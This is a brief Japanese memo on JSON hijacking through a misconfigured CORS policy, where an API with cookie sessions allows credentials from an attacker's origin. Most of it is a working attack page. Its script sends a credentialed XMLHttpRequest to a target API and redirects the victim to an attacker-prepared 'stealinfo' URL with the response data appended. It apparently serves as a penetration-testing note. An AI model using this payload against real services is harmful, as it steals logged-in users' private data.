# JSONハイジャック/JSON Hijack

今できることは
Cookieでセッション管理してる

Access-Control-Allow-Credential:true
Access-Control-Allow-Origin:攻撃サイト

ヘッダが返るようなクソAPIがあると
被害者が罠ページにアクセスすることでデータが攻撃者の元に送られる

## 攻撃コード (fetchで書き換えたい)

```
<html>
<body>
<script>
 var target = 'https://site/btc/api/supplier-of-company?companyId=11906190002';
 var method = 'GET';
 var req = new XMLHttpRequest();
 req.onload = reqListener;
 req.open(method, target, true);
 req.withCredentials = true;
 req.send();

function reqListener(){
 location = '//(攻撃者が用意した罠サイト)/stealinfo?info=' + this.responseText;
}
</script>
</body>
</html>

```